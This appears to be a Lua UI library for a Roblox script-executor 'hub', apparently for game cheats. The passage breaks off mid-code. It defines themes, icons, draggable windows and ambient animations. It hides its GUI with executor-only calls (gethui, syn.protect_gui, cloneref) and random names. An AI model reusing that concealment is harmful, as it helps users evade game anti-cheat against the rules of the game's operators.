local function geniter(f, s, c)
	if type(f) ~= "function" then
		local mt = getmetatable(f)

		if type(mt) == "table" and mt.__iter then
			f, s, c = mt.__iter(f)
		elseif type(f) == "table" then
			f, s, c = next, f, nil
		end
	end

	return function()
		local r = table.pack(f(s, c))

		if r[1] == nil then
			return false
		end

		c = r[1]

		return true, table.unpack(r, 1, r.n)
	end
end

_G.__TSUO_UI_PODA_OK = true

local function v4(p1)
	local service = game:GetService(p1)

	if type(cloneref) == "function" then
		local ok, result = pcall(cloneref, service)

		if ok and result then
			return result
		end
	end

	return service
end

local Players = v4("Players")
local RunService = v4("RunService")
local UserInputService = v4("UserInputService")
local TweenService = v4("TweenService")
local Workspace = v4("Workspace")
local LocalPlayer = Players.LocalPlayer
local v14 = UserInputService.TouchEnabled and not UserInputService.MouseEnabled

local function v15(p2, p3)
	local Parent = p2
	local n1 = 0

	while true do
		if not Parent or not (n1 < 12) then
			return nil
		end

		if Parent:IsA("ScrollingFrame") then
			break
		end

		Parent = Parent.Parent
		n1 += 1
	end

	if p3 then
		if Parent:GetAttribute("_tsuoScrollAntes") == nil then
			Parent:SetAttribute("_tsuoScrollAntes", Parent.ScrollingEnabled)
		end

		Parent.ScrollingEnabled = false
	else
		local attribute = Parent:GetAttribute("_tsuoScrollAntes")

		Parent.ScrollingEnabled = attribute == nil and true or attribute
		Parent:SetAttribute("_tsuoScrollAntes", nil)
	end

	return Parent
end
local function v19()
	local ok, result = pcall(function()
		return UserInputService:GetFocusedTextBox()
	end)
	local v22 = ok and result ~= nil

	return v22
end
local function v23(p4)
	local s1 = ""
	local n2 = 1
	local v26 = p4 or 12

	for i = n2, v26 do
		s1 ..= string.char(math.random(97, 122))
	end

	return s1
end

local t1 = {
	info = "rbxassetid://6023426915",
	info2 = "rbxassetid://10723415903",
	idcard = "rbxassetid://10709811834",
	crosshair = "rbxassetid://7733765307",
	crosshair2 = "rbxassetid://6035047409",
	eye = "rbxassetid://6031763426",
	move = "rbxassetid://6034287594",
	users = "rbxassetid://10747373426",
	speed = "rbxassetid://6026681578",
	bolt = "rbxassetid://6034684949",
	electricity = "rbxassetid://10723345749",
	sun = "rbxassetid://7734068495",
	moon = "rbxassetid://10734897102",
	mountain = "rbxassetid://10734897665",
	waves = "rbxassetid://10747376931",
	sword = "rbxassetid://10734975692",
	hammer = "rbxassetid://10723405360",
	anchor = "rbxassetid://10709761530",
	sailboat = "rbxassetid://10734941354",
	droplets = "rbxassetid://10734883356",
	shield = "rbxassetid://6035078889",
	key = "rbxassetid://7733965118",
	compass = "rbxassetid://10709811445",
	home = "rbxassetid://7733960981",
	volleyball = "rbxassetid://6034227139",
	music = "rbxassetid://7734020554",
	pencil = "rbxassetid://7734022107",
	palette = "rbxassetid://6034316009",
	game = "rbxassetid://6034227061",
	ghost = "rbxassetid://10723396107",
	reward = "rbxassetid://6023426978",
	coin = "rbxassetid://6034973115",
	trophy = "rbxassetid://10747363809",
	shopping = "rbxassetid://10734952479",
	box = "rbxassetid://10734909540",
	hanger = "rbxassetid://6035107931",
	shirt = "rbxassetid://10734952036",
	watch = "rbxassetid://10747376722",
	glasses = "rbxassetid://10723397895",
	camera = "rbxassetid://6034513887",
	ruler = "rbxassetid://6035078918",
	clock = "rbxassetid://6034983856",
	belloff = "rbxassetid://10709775320",
	bell = "rbxassetid://6034304908",
	location = "rbxassetid://10734886004",
	map = "rbxassetid://10734886202",
	scroll = "rbxassetid://10734943448",
	skull = "rbxassetid://10734962068",
	bone = "rbxassetid://10709781605",
	hands = "rbxassetid://10723405649",
	eye = "rbxassetid://6031763426",
	eyeoff = "rbxassetid://10723346871",
	activity = "rbxassetid://10709752035",
	fruit = "rbxassetid://10709790875",
	egg = "rbxassetid://10723345518",
	clover = "rbxassetid://10709806995",
	flower = "rbxassetid://10723377305",
	wrench = "rbxassetid://7743878358",
	misc = "rbxassetid://6034509993",
	settings = "rbxassetid://10734950309",
	sentings2 = "rbxassetid://10734950020",
	refresh = "rbxassetid://10734933222",
	rotate = "rbxassetid://10734940654",
	circlecheck = "rbxassetid://10709790387",
	messagecircle = "rbxassetid://10734888000",
	play = "rbxassetid://10734923549",
	click = "rbxassetid://10734898355",
	shuffle = "rbxassetid://10734953451",
	side = "rbxassetid://10709812485",
	trash = "rbxassetid://6022668885"
}

local function v29(p5, p6)
	if p5 == nil or p5 == "" then
		return p6
	end

	local v30 = t1[p5]

	if v30 then
		return v30
	end

	if string.find(tostring(p5), "rbxasset") then
		return p5
	end

	return p6 or t1.info
end

local t2 = {
	Lepo = {
    accent = Color3.fromRGB(255, 0, 0),
    accent2 = Color3.fromRGB(170, 0, 0),
    panel = Color3.fromRGB(18, 18, 18),
    panelTop = Color3.fromRGB(24, 24, 24),
    panel2 = Color3.fromRGB(21, 21, 21),
    row = Color3.fromRGB(28, 28, 28),
    para = Color3.fromRGB(23, 23, 23),
    inputBg = Color3.fromRGB(36, 36, 36),
    pillBg = Color3.fromRGB(42, 42, 42),
    ddHover = Color3.fromRGB(37, 37, 37),
    togOff = Color3.fromRGB(51, 51, 51),
    knobOff = Color3.fromRGB(207, 207, 207),
    pvTop = Color3.fromRGB(20, 20, 20),
    pvBot = Color3.fromRGB(12, 12, 12),
    txt = Color3.fromRGB(247, 236, 238),
    dim = Color3.fromRGB(176, 138, 146),
    lav = Color3.fromRGB(243, 198, 204),
    lav2 = Color3.fromRGB(234, 168, 176),
    line = Color3.fromRGB(255, 255, 255),
    hole = Color3.fromRGB(10, 10, 10)
},
	Dark = {
                accent = Color3.fromRGB(150, 160, 185),
                accent2 = Color3.fromRGB(104, 113, 138),
                panel = Color3.fromRGB(8, 8, 10),
                panelTop = Color3.fromRGB(13, 13, 16),
                panel2 = Color3.fromRGB(11, 11, 14),
                row = Color3.fromRGB(17, 17, 21),
                para = Color3.fromRGB(13, 13, 16),
                inputBg = Color3.fromRGB(22, 22, 27),
                pillBg = Color3.fromRGB(27, 27, 33),
                ddHover = Color3.fromRGB(20, 20, 26),
                togOff = Color3.fromRGB(45, 45, 54),
                knobOff = Color3.fromRGB(205, 205, 214),
                pvTop = Color3.fromRGB(14, 14, 18),
                pvBot = Color3.fromRGB(7, 7, 9),
                txt = Color3.fromRGB(232, 232, 240),
                dim = Color3.fromRGB(150, 150, 165),
                lav = Color3.fromRGB(180, 186, 205),
                lav2 = Color3.fromRGB(160, 166, 188),
                line = Color3.fromRGB(255, 255, 255),
                hole = Color3.fromRGB(3, 3, 5)
        },
        White = {
		accent = Color3.fromRGB(124, 58, 237),
		accent2 = Color3.fromRGB(91, 33, 182),
		panel = Color3.fromRGB(244, 242, 250),
		panelTop = Color3.fromRGB(255, 255, 255),
		panel2 = Color3.fromRGB(236, 233, 244),
		row = Color3.fromRGB(255, 255, 255),
		para = Color3.fromRGB(239, 236, 246),
		inputBg = Color3.fromRGB(233, 229, 242),
		pillBg = Color3.fromRGB(229, 224, 239),
		ddHover = Color3.fromRGB(226, 220, 240),
		togOff = Color3.fromRGB(206, 199, 222),
		knobOff = Color3.fromRGB(255, 255, 255),
		pvTop = Color3.fromRGB(239, 236, 248),
		pvBot = Color3.fromRGB(226, 222, 240),
		txt = Color3.fromRGB(36, 29, 56),
		dim = Color3.fromRGB(109, 101, 144),
		lav = Color3.fromRGB(91, 33, 182),
		lav2 = Color3.fromRGB(124, 58, 237),
		line = Color3.fromRGB(26, 16, 48),
		hole = Color3.fromRGB(226, 221, 238)
	},
	Ocean = {
		accent = Color3.fromRGB(56, 189, 248),
		accent2 = Color3.fromRGB(2, 132, 199),
		panel = Color3.fromRGB(8, 26, 41),
		panelTop = Color3.fromRGB(11, 34, 51),
		panel2 = Color3.fromRGB(10, 31, 48),
		row = Color3.fromRGB(14, 42, 63),
		para = Color3.fromRGB(10, 32, 50),
		inputBg = Color3.fromRGB(16, 48, 73),
		pillBg = Color3.fromRGB(18, 51, 73),
		ddHover = Color3.fromRGB(18, 53, 77),
		togOff = Color3.fromRGB(29, 58, 80),
		knobOff = Color3.fromRGB(183, 209, 224),
		pvTop = Color3.fromRGB(10, 36, 56),
		pvBot = Color3.fromRGB(5, 21, 32),
		txt = Color3.fromRGB(232, 244, 250),
		dim = Color3.fromRGB(143, 176, 194),
		lav = Color3.fromRGB(191, 231, 247),
		lav2 = Color3.fromRGB(165, 220, 242),
		line = Color3.fromRGB(255, 255, 255),
		hole = Color3.fromRGB(4, 16, 26)
	},
	Blood = {
		accent = Color3.fromRGB(239, 68, 68),
		accent2 = Color3.fromRGB(153, 27, 27),
		panel = Color3.fromRGB(29, 9, 13),
		panelTop = Color3.fromRGB(42, 13, 18),
		panel2 = Color3.fromRGB(36, 11, 16),
		row = Color3.fromRGB(46, 15, 21),
		para = Color3.fromRGB(37, 12, 17),
		inputBg = Color3.fromRGB(58, 20, 27),
		pillBg = Color3.fromRGB(56, 19, 26),
		ddHover = Color3.fromRGB(61, 21, 29),
		togOff = Color3.fromRGB(69, 24, 33),
		knobOff = Color3.fromRGB(217, 184, 189),
		pvTop = Color3.fromRGB(38, 10, 15),
		pvBot = Color3.fromRGB(18, 5, 10),
		txt = Color3.fromRGB(247, 236, 238),
		dim = Color3.fromRGB(176, 138, 146),
		lav = Color3.fromRGB(243, 198, 204),
		lav2 = Color3.fromRGB(234, 168, 176),
		line = Color3.fromRGB(255, 255, 255),
		hole = Color3.fromRGB(14, 4, 8)
	},
	Banana = {
		accent = Color3.fromRGB(255, 209, 26),
		accent2 = Color3.fromRGB(224, 164, 0),
		panel = Color3.fromRGB(20, 18, 10),
		panelTop = Color3.fromRGB(28, 25, 14),
		panel2 = Color3.fromRGB(24, 22, 12),
		row = Color3.fromRGB(30, 27, 15),
		para = Color3.fromRGB(25, 22, 12),
		inputBg = Color3.fromRGB(40, 36, 18),
		pillBg = Color3.fromRGB(46, 41, 20),
		ddHover = Color3.fromRGB(41, 37, 17),
		togOff = Color3.fromRGB(56, 50, 26),
		knobOff = Color3.fromRGB(224, 219, 199),
		pvTop = Color3.fromRGB(22, 20, 11),
		pvBot = Color3.fromRGB(14, 13, 7),
		txt = Color3.fromRGB(245, 242, 230),
		dim = Color3.fromRGB(162, 152, 118),
		lav = Color3.fromRGB(255, 236, 170),
		lav2 = Color3.fromRGB(255, 228, 130),
		line = Color3.fromRGB(255, 255, 255),
		hole = Color3.fromRGB(12, 11, 6)
	},
	Emerald = {
		accent = Color3.fromRGB(52, 211, 153),
		accent2 = Color3.fromRGB(5, 150, 105),
		panel = Color3.fromRGB(8, 26, 20),
		panelTop = Color3.fromRGB(11, 34, 26),
		panel2 = Color3.fromRGB(10, 31, 24),
		row = Color3.fromRGB(14, 42, 32),
		para = Color3.fromRGB(10, 32, 25),
		inputBg = Color3.fromRGB(16, 48, 38),
		pillBg = Color3.fromRGB(18, 51, 40),
		ddHover = Color3.fromRGB(18, 53, 41),
		togOff = Color3.fromRGB(29, 58, 47),
		knobOff = Color3.fromRGB(199, 224, 214),
		pvTop = Color3.fromRGB(10, 36, 28),
		pvBot = Color3.fromRGB(5, 21, 16),
		txt = Color3.fromRGB(232, 250, 242),
		dim = Color3.fromRGB(143, 194, 176),
		lav = Color3.fromRGB(191, 247, 224),
		lav2 = Color3.fromRGB(165, 242, 210),
		line = Color3.fromRGB(255, 255, 255),
		hole = Color3.fromRGB(4, 16, 12)
	},
	Sakura = {
		accent = Color3.fromRGB(244, 114, 182),
		accent2 = Color3.fromRGB(219, 39, 119),
		panel = Color3.fromRGB(250, 244, 247),
		panelTop = Color3.fromRGB(255, 255, 255),
		panel2 = Color3.fromRGB(246, 236, 241),
		row = Color3.fromRGB(255, 255, 255),
		para = Color3.fromRGB(249, 240, 245),
		inputBg = Color3.fromRGB(245, 232, 240),
		pillBg = Color3.fromRGB(243, 228, 237),
		ddHover = Color3.fromRGB(246, 226, 237),
		togOff = Color3.fromRGB(226, 199, 213),
		knobOff = Color3.fromRGB(255, 255, 255),
		pvTop = Color3.fromRGB(250, 240, 246),
		pvBot = Color3.fromRGB(242, 226, 236),
		txt = Color3.fromRGB(74, 30, 52),
		dim = Color3.fromRGB(150, 108, 130),
		lav = Color3.fromRGB(219, 39, 119),
		lav2 = Color3.fromRGB(244, 114, 182),
		line = Color3.fromRGB(60, 20, 44),
		hole = Color3.fromRGB(238, 221, 231)
	}
}
local t3 = {
	winTr = 0.06,
	cardTr = 0.12,
	bCard = 0.96,
	bDiv = 0.95,
	bInput = 0.94,
	bAccent = 0.72
}

for k, v in pairs(t2.Dark) do
	t3[k] = v
end

local function v35(p7, p8, p9)
	local instance = Instance.new(p7)
	local v37 = p8 or {}

	for k, v in pairs(v37) do
		instance[k] = v
	end

	if p9 then
		instance.Parent = p9
	end

	return instance
end
local function v40(p10, p11)
	return v35("UICorner", {
		CornerRadius = UDim.new(0, p11 or 8)
	}, p10)
end
local function v41(p12, p13, p14, p15)
	return v35("UIStroke", {
		Color = p13 or t3.accent,
		Transparency = p14 or 0.5,
		Thickness = p15 or 1,
		ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	}, p12)
end
local function v42(p16, p17, p18, p19, p20)
	local v43 = v35
	local s2 = "UIPadding"
	local n3 = 0
	local t4 = {
		PaddingTop = UDim.new(n3, p17 or 0),
		PaddingBottom = UDim.new(n3, p18 or p17 or 0),
		PaddingLeft = UDim.new(n3, p19 or p17 or 0),
		PaddingRight = UDim.new(n3, p20 or p19 or p17 or 0)
	}

	return v43(s2, t4, p16)
end
local function v47(p21, p22, p23, p24, p25)
	local ok, result = pcall(function()
		return TweenService:Create(p21, TweenInfo.new(p22 or 0.18, p24 or Enum.EasingStyle.Quint, p25 or Enum.EasingDirection.Out), p23)
	end)

	if ok and result then
		result:Play()
	end

	local v50 = ok and result or nil

	return v50
end
local function v51(p26, p27)
	local Frame = v35("Frame", {
		Size = UDim2.new(1, 0, 1, 0),
		BackgroundColor3 = t3.accent,
		BackgroundTransparency = 1,
		BorderSizePixel = 0,
		ZIndex = (p26.ZIndex or 1) + 4
	}, p26)

	v40(Frame, p27 or 8)

	local UIGradient = v35("UIGradient", {
		Offset = Vector2.new(-1, 0),
		Transparency = NumberSequence.new({
			NumberSequenceKeypoint.new(0, 1),
			NumberSequenceKeypoint.new(0.4, 1),
			NumberSequenceKeypoint.new(0.5, 0.42),
			NumberSequenceKeypoint.new(0.6, 1),
			NumberSequenceKeypoint.new(1, 1)
		})
	}, Frame)

	p26.InputBegan:Connect(function(input)
		if input.UserInputType ~= Enum.UserInputType.MouseButton1 and input.UserInputType ~= Enum.UserInputType.Touch then
			return
		end

		Frame.BackgroundColor3 = t3.accent
		Frame.BackgroundTransparency = 0.9
		UIGradient.Offset = Vector2.new(-1, 0)
		v47(UIGradient, 0.55, {
			Offset = Vector2.new(1, 0)
		})
		task.delay(0.55, function()
			pcall(function()
				Frame.BackgroundTransparency = 1
			end)
		end)
	end)

	return Frame
end
local function v54(p28)
	local Position = p28.Position

	task.spawn(function()
		for _, v in ipairs({
			5,
			-5,
			3,
			-3,
			0
		}) do
			v47(p28, 0.045, {
				Position = UDim2.new(Position.X.Scale, Position.X.Offset + v, Position.Y.Scale, Position.Y.Offset)
			}, Enum.EasingStyle.Linear)
			task.wait(0.05)
		end

		pcall(function()
			p28.Position = Position
		end)
	end)
end
local function v58(p29, p30)
	local UIScale = v35("UIScale", {
		Scale = 1
	}, p29)

	p29.InputBegan:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
			v47(UIScale, 0.07, {
				Scale = p30 or 0.95
			})
		end
	end)
	p29.InputEnded:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1 then
			v47(UIScale, 0.22, {
				Scale = 1
			}, Enum.EasingStyle.Back)
		elseif input.UserInputType == Enum.UserInputType.Touch then
			v47(UIScale, 0.22, {
				Scale = 1
			}, Enum.EasingStyle.Back)

			return
		end
	end)

	return UIScale
end
local function v60(p31)
	if not p31 then
		return "—"
	end

	if typeof(p31) ~= "EnumItem" then
		return tostring(p31)
	end

	local v61 = tostring(p31)

	if p31.EnumType == Enum.UserInputType then
		return (v61:gsub("Enum%.UserInputType%.", ""):gsub("MouseButton", "Mouse"))
	end

	return (v61:gsub("Enum%.KeyCode%.", ""))
end
local function v62(p32, p33, p34, p35, p36, p37, p38, p39)
	local u63 = false
	local n4 = 0
	local t5 = {
		[Enum.UserInputType.MouseButton1] = true,
		[Enum.UserInputType.MouseButton2] = true,
		[Enum.UserInputType.MouseButton3] = true
	}

	pcall(function()
		if Enum.UserInputType.MouseButton4 then
			t5[Enum.UserInputType.MouseButton4] = true
		end

		if Enum.UserInputType.MouseButton5 then
			t5[Enum.UserInputType.MouseButton5] = true
		end
	end)
	p32.MouseButton1Click:Connect(function()
		u63 = true
		n4 = os.clock()
		p32.Text = "..."

		if p38 then
			p38(true)
		end
	end)
	table.insert(p35, p36.InputBegan:Connect(function(input)
		if not u63 then
			if v19() then
				return
			end

			local v66 = p33()

			if not v66 then
				return
			end

			if (typeof(v66) == "EnumItem" and v66.EnumType == Enum.KeyCode and input.KeyCode == v66 or typeof(v66) == "EnumItem" and v66.EnumType == Enum.UserInputType and input.UserInputType == v66) and p39 then
				p39()
			end

			return
		end

		local UserInputType = input.UserInputType

		if UserInputType ~= Enum.UserInputType.Keyboard then
			if not t5[UserInputType] then
				return
			end

			if UserInputType == Enum.UserInputType.MouseButton1 and os.clock() - n4 < 0.25 then
				return
			end

			p34(UserInputType)
		elseif input.KeyCode == Enum.KeyCode.Escape then
			p34(nil)
		elseif input.KeyCode ~= Enum.KeyCode.Unknown then
			p34(input.KeyCode)
		end

		p32.Text = v60(p33())
		u63 = false

		if p38 then
			p38(false)
		end

		if p37 then
			pcall(p37, p33())
		end
	end))
end
local function v68(p40)
	local Frame = v35("Frame", {
		Size = UDim2.new(1, -8, 0, 2),
		Position = UDim2.fromOffset(4, 3),
		BackgroundColor3 = Color3.new(1, 1, 1),
		BackgroundTransparency = 0.82,
		BorderSizePixel = 0,
		ZIndex = (p40.ZIndex or 1) + 1
	}, p40)

	v40(Frame, 2)

	local v70 = v35
	local s3 = "Frame"
	local v72 = v70(s3, {
		Size = UDim2.new(1, -8, 0, 2),
		Position = UDim2.new(0, 4, 1, -5),
		BackgroundColor3 = Color3.new(0, 0, 0),
		BackgroundTransparency = 0.7,
		BorderSizePixel = 0,
		ZIndex = (p40.ZIndex or 1) + 1
	}, p40)

	v40(v72, 2)

	return Frame, v72
end
local function v73(p41)
	return (string.upper(tostring(p41 or "")):gsub("(.)", "%1 "):gsub("%s+$", ""))
end
local function v74(p42)
	return (tostring(p42 or ""):gsub("&", "&amp;"):gsub("<", "&lt;"):gsub(">", "&gt;"))
end
local function v75(p43, p44)
	local Frame = v35("Frame", {
		Size = UDim2.fromOffset(15, 15),
		BackgroundTransparency = 1
	}, p43)
	local Frame2 = v35("Frame", {
		Size = UDim2.fromOffset(10, 10),
		BackgroundTransparency = 1
	}, Frame)

	v40(Frame2, 5)

	local v78 = v41(Frame2, p44 or t3.lav2, 0, 2)
	local v79 = v35
	local s4 = "Frame"
	local t6 = {
		Size = UDim2.fromOffset(6, 2),
		Position = UDim2.fromOffset(9, 10),
		Rotation = 45,
		BackgroundColor3 = p44 or t3.lav2,
		BorderSizePixel = 0
	}

	t6.AnchorPoint = Vector2.new(0, 0.5)

	local v82 = v79(s4, t6, Frame)

	local function v83(p45)
		v78.Color = p45
		v82.BackgroundColor3 = p45
	end

	return Frame, v83
end
local function v84(p46, p47, p48, p49, p50)
	local u85 = false
	local u86 = false
	local vector2 = Vector2.zero
	local vector22 = Vector2.zero

	local function v89(p51, p52)
		if not p49 then
			return p51, p52
		end

		local CurrentCamera = Workspace.CurrentCamera
		local ViewportSize = CurrentCamera and CurrentCamera.ViewportSize or Vector2.new(1280, 720)
		local AbsoluteSize = p47.AbsoluteSize

		return math.clamp(p51, -math.floor(AbsoluteSize.X * 0.5), math.max(0, math.floor(ViewportSize.X - AbsoluteSize.X * 0.5))), math.clamp(p52, 0, math.max(0, math.floor(ViewportSize.Y - 48)))
	end

	table.insert(p48, p46.InputBegan:Connect(function(input)
		if input.UserInputType ~= Enum.UserInputType.MouseButton1 and input.UserInputType ~= Enum.UserInputType.Touch then
			return
		end

		if p50 and p50() then
			return
		end

		u85 = true
		u86 = false
		vector2 = Vector2.new(input.Position.X, input.Position.Y)
		vector22 = Vector2.new(p47.Position.X.Offset, p47.Position.Y.Offset)
	end))
	table.insert(p48, UserInputService.InputChanged:Connect(function(input)
		if not u85 then
			return
		end

		if p50 and p50() then
			u85 = false

			return
		end

		if input.UserInputType ~= Enum.UserInputType.MouseMovement and input.UserInputType ~= Enum.UserInputType.Touch then
			return
		end

		local v93 = Vector2.new(input.Position.X, input.Position.Y) - vector2

		if v93.Magnitude > 6 then
			u86 = true
		end

		if not u86 then
			return
		end

		local v94, v95 = v89(vector22.X + v93.X, vector22.Y + v93.Y)

		p47.Position = UDim2.fromOffset(v94, v95)
	end))
	table.insert(p48, UserInputService.InputEnded:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1 then
			u85 = false
		elseif input.UserInputType == Enum.UserInputType.Touch then
			u85 = false

			return
		end
	end))

	local function v96()
		return u86
	end

	return v96
end

local t7 = {}

t7.__index = t7
t7._activeSG = nil
t7.CreateWindow = function(p53, p54)
	local v98 = p54 or {}

	if t7._activeSG then
		pcall(function()
			t7._activeSG:Destroy()
		end)
	end

	if v98.Theme and t2[v98.Theme] then
		for k, v in pairs(t2[v98.Theme]) do
			t3[k] = v
		end
	end

	if v98.Accent then
		t3.accent = v98.Accent
		t3.accent2 = v98.Accent:Lerp(Color3.new(0, 0, 0), 0.28)
	end

	local function v101()
		return ColorSequence.new(t3.accent2, t3.accent)
	end

	local ViewportSize = Workspace.CurrentCamera and Workspace.CurrentCamera.ViewportSize or Vector2.new(1280, 720)
	-- LepoHub responsive sizing.
	local v103 = math.clamp(math.floor(ViewportSize.X * 0.70), 320, 820)
	local v104 = math.floor(v103 * 0.52)

	if ViewportSize.Y * 0.84 < v104 then
		v104 = math.floor(ViewportSize.Y * 0.84)
	end

	-- Character preview is shown only on mobile.
	local v105 = v14 and v98.Preview ~= false and math.clamp(math.floor(v103 * 0.22), 112, 150) or 0
	local t8 = {}
	local t9 = {}
	local obj

	local function v109(p55)
		table.insert(t9, p55)
		p55()
	end
	local function v110(p56, p57, p58)
		v109(function()
			pcall(function()
				p56[p57] = t3[p58]
			end)
		end)

		return p56
	end

	local ScreenGui = v35("ScreenGui", {
		Name = v23(),
		ResetOnSpawn = false,
		IgnoreGuiInset = true,
		DisplayOrder = 999999,
		ZIndexBehavior = Enum.ZIndexBehavior.Sibling
	})
	local v112 = false

	if type(gethui) == "function" then
		v112 = pcall(function()
			ScreenGui.Parent = gethui()
		end)
	end

	if not v112 and type(syn) == "table" and syn.protect_gui then
		v112 = pcall(function()
			syn.protect_gui(ScreenGui)
			ScreenGui.Parent = v4("CoreGui")
		end)
	end

	if not (v112 or pcall(function()
		ScreenGui.Parent = v4("CoreGui")
	end)) then
		ScreenGui.Parent = LocalPlayer:WaitForChild("PlayerGui")
	end

	t7._activeSG = ScreenGui

	local Frame = v35("Frame", {
		Size = UDim2.fromOffset(v103, v104),
		Position = UDim2.fromOffset(math.floor((ViewportSize.X - v103) / 2), math.floor((ViewportSize.Y - v104) / 2)),
		BackgroundTransparency = 1,
		Active = true
	}, ScreenGui)
	local UIScale = v35("UIScale", {
		Scale = 0
	}, Frame)
	local u115 = math.clamp(v98.Scale or (ViewportSize.X < 900 and 0.82 or 1), 0.65, 1.3)
	local u116 = false

	v35("ImageLabel", {
		Image = "rbxassetid://6015897843",
		ScaleType = Enum.ScaleType.Slice,
		SliceCenter = Rect.new(49, 49, 450, 450),
		ImageColor3 = Color3.new(0, 0, 0),
		ImageTransparency = 0.58,
		BackgroundTransparency = 1,
		Size = UDim2.new(1, 40, 1, 40),
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.new(0.5, 0, 0.5, 7),
		ZIndex = 0
	}, Frame)

	local Frame2 = v35("Frame", {
		Size = UDim2.new(1, 0, 1, 0),
		BackgroundColor3 = Color3.new(1, 1, 1),
		BackgroundTransparency = t3.winTr,
		BorderSizePixel = 0,
		ClipsDescendants = true,
		ZIndex = 1
	}, Frame)

	v40(Frame2, 16)

	local Frame3 = v35("Frame", {
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.new(0.5, 0, 0.5, 0),
		Size = UDim2.new(1, -10, 1, -10),
		BackgroundTransparency = 1,
		ClipsDescendants = true,
		ZIndex = 0
	}, Frame2)

	v40(Frame3, 12)

	local v119 = math.clamp(56 / v104, 0.01, 0.99)
	local UIGradient = v35("UIGradient", {
		Rotation = 90,
		Color = ColorSequence.new({
			ColorSequenceKeypoint.new(0, t3.panelTop),
			ColorSequenceKeypoint.new(v119, t3.panel),
			ColorSequenceKeypoint.new(1, t3.panel)
		})
	}, Frame2)
	local v121 = v41(Frame2, Color3.new(1, 1, 1), 0.45, 1.5)
	local UIGradient2 = v35("UIGradient", {
		Rotation = 90,
		Color = ColorSequence.new(t3.accent, t3.accent2),
		Transparency = NumberSequence.new(0, 0.45)
	}, v121)

	task.spawn(function()
		while v121 do
			if v121.Parent then
				v47(v121, 2.4, {
					Transparency = 0.6
				}, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut)
				task.wait(2.4)

				if v121 and v121.Parent then
					v47(v121, 2.4, {
						Transparency = 0.34
					}, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut)
					task.wait(2.4)

					continue
				end
			end

			break
		end
	end)

	local t10 = {
		"particles",
		"rain",
		"snow",
		"stars",
		"aurora",
		"tunnel",
		"water",
		"grid",
		"bubbles"
	}
	local Ambient = v98.Ambient == false and "off" or v98.Ambient or "particles"

	if type(Ambient) ~= "string" then
		Ambient = "particles"
	end

	local t11 = {}
	local t12 = {}

	local function v127()
		return v35("ImageLabel", {
			Image = "rbxassetid://266543268",
			BackgroundTransparency = 1,
			ImageColor3 = t3.accent,
			ImageTransparency = 1,
			AnchorPoint = Vector2.new(0.5, 0.5),
			Size = UDim2.fromOffset(4, 4),
			ZIndex = 0
		}, Frame3)
	end
	local function v128(p59, p60)
		p59.x = math.random(10, v103 - 10)
		p59.ph = math.random() * math.pi * 2

		if Ambient == "rain" then
			p59.y = p60 and math.random(0, v104) or -8
			p59.sp = -(90 + math.random() * 120)
			p59.sw = 0
			p59.tr = 0.72 + math.random() * 0.15
			p59.img.Size = UDim2.fromOffset(2, math.random(10, 20))
		elseif Ambient == "snow" then
			p59.y = p60 and math.random(0, v104) or -8
			p59.sp = -(14 + math.random() * 20)
			p59.sw = 6 + math.random() * 12
			p59.tr = 0.55 + math.random() * 0.25

			local v129 = math.random(2, 4)

			p59.img.Size = UDim2.fromOffset(v129, v129)
		elseif Ambient == "stars" then
			p59.y = math.random(10, v104 - 10)
			p59.sp = 0
			p59.sw = 0
			p59.tw = 0.6 + math.random() * 1.6

			local v130 = math.random(2, 4)

			p59.img.Size = UDim2.fromOffset(v130, v130)
		else
			p59.y = p60 and math.random(0, v104) or v104 + 8
			p59.sp = 9 + math.random() * 16
			p59.sw = 4 + math.random() * 10
			p59.tr = 0.7 + math.random() * 0.18

			local v131 = math.random(2, 5)

			p59.img.Size = UDim2.fromOffset(v131, v131)
		end
	end
	local function v132()
		for _, v in ipairs(t11) do
			pcall(function()
				v.img:Destroy()
			end)
		end

		for _, v in ipairs(t12) do
			pcall(function()
				v:Destroy()
			end)
		end

		t11 = {}
		t12 = {}

		if Ambient == "off" then
			return
		end

		if Ambient == "aurora" then
			for i = 1, 3 do
				local accent = i == 1 and t3.accent or i == 2 and t3.accent2 or t3.accent:Lerp(t3.accent2, 0.5)
				local v139 = math.floor(v103 * (0.58 + 0.12 * i))
				local v140 = v35
				local s5 = "ImageLabel"
				local t13 = {
					Image = "rbxassetid://266543268",
					BackgroundTransparency = 1,
					ImageColor3 = accent
				}
				local v143 = i == 3

				t13.ImageTransparency = v143 and 0.93 or 0.9
				t13.AnchorPoint = Vector2.new(0.5, 0.5)
				t13.Size = UDim2.fromOffset(v139, v139)
				t13.Position = UDim2.new(0.5, 0, 0.5, 0)
				t13.ZIndex = 0
				t12[i] = v140(s5, t13, Frame3)
			end

			return
		end

		if Ambient == "tunnel" then
			for i = 1, 7 do
				local Frame4 = v35("Frame", {
					BackgroundTransparency = 1,
					AnchorPoint = Vector2.new(0.5, 0.5),
					Position = UDim2.new(0.5, 0, 0.5, 0),
					Size = UDim2.fromOffset(16, 16),
					ZIndex = 0
				}, Frame3)

				v35("UICorner", {
					CornerRadius = UDim.new(1, 0)
				}, Frame4)
				t11[i] = {
					img = Frame4,
					ring = true,
					stroke = v41(Frame4, t3.accent, 1, 2),
					prog = (i - 1) / 7,
					thickMul = 0.6 + i % 3 * 0.35,
					brightMul = 0.72 + i * 3 % 5 / 5 * 0.4
				}
			end

			return
		end

		if Ambient == "water" then
			local v146 = math.floor(v104 * 0.32)

			for i = 1, 22 do
				local Frame4 = v35("Frame", {
					BackgroundColor3 = t3.accent,
					BorderSizePixel = 0,
					AnchorPoint = Vector2.new(0.5, 1),
					Position = UDim2.new((i - 0.5) / 22, 0, 1, 0),
					Size = UDim2.new(0.051454545454545454, 0, 0, v146),
					BackgroundTransparency = 0.6,
					ZIndex = 0
				}, Frame3)

				v35("UIGradient", {
					Rotation = 90,
					Color = ColorSequence.new(t3.accent2, t3.accent),
					Transparency = NumberSequence.new({
						NumberSequenceKeypoint.new(0, 0.45),
						NumberSequenceKeypoint.new(1, 0.12)
					})
				}, Frame4)
				t11[i] = {
					img = Frame4,
					foam = v35("Frame", {
